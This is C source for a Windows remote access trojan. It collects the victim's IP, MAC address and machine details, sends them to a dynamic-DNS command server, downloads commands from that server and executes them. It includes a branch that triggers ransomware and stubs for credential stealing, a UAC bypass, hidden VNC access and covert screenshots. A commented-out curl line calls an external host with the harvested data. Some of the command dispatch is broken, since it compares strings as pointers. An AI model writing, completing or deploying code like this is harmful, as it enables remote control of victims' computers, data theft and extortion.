#include <WinSock2.h>
#include <ws2tcpip.h>
#include <iphlpapi.h>
#include <Windows.h>

#pragma comment(lib, "Ws2_32.lib")
#pragma comment(lib, "User32.lib")
#pragma comment(lib, "iphlpapi.lib")

	struct pc_info
	{
		char *Key;
		char *Ip;
		char *MAC;
		char *Model;
	};

char *getdns(); // Obtain a DINAMIC DNS
int psend();
char *pget();
int psslend();
char *psslget();
char *execute();
int start();
struct pc_info getpcinfo();
int pmsg();



int WINAPI WinMain()
{
	// execute("cmd.exe /C \"ipconfig && pause\""); // TEST Execute Command
	// SAVE THE URL (DINAMIC DNS)
	char *dns[512];
	char content[2000];
	getdns(dns, sizeof(dns));

	// Make Data structure for ip and PC info

	struct pc_info pc = getpcinfo();
	
	//while (0) // MAIN LOOP
	//{

		//SEND IP, CONFIRM DATA
		char url[512];

		snprintf(url, sizeof(url),"variable=Connection&Key=%s&Ip=%s&MAC=%s&Model=%s",
   		pc.Key,
    	pc.Ip,
    	pc.MAC,
    	pc.Model);
		// Receive Command Buffer (via POST Response)
		psslend(dns, url); // ENVIO DATOS
		char response[8192];
		char *res = psslget(dns, "/buffer.txt", response, sizeof(response));
		if (res != NULL) {
			execute(res);
		}

		///////////// COMMANDS (PLUGINS) /EXTRAS
		if (res == "ransomware")
		{
			start("Temporal-PASSWORD");
		}
		else if (res == "stealer")
		{
			// esto lo hace el swag 
		}
		else if (res == "uac")
		{
			// UAC BYPASS
		}
		else if (res == "VNC")
		{
			// VNC Connection
		}
		else if (res == "Screenshot")
		{
			// Screenshot (Invis)
		}
		// Search commands whit arguments:

		if (strncmp(res, "msg", 3) == 0) {

  		  char *space = strchr(res, ' ');
 		   if (space != NULL) {

		  pmsg(space + 1);
 		   } else {
    
      	  pmsg("");
   	 }
}


		//psend(dns, "variable=Connection&Key=XXXXXXX&Ip=0.0.0.0&MAC=FF-00&Model=Thinkpad");
		
		//system("curl \"https://php-889f7.wasmer.app/peticion.php?variable=Connection&Key=2334x224&Ip=0.0.0.0&MAC=FF-00&Model=Thinkpad\" && pause");
		// GET COMMAND RELAY
		//pget(dns,"Content");
	//}
	
    return (0);
}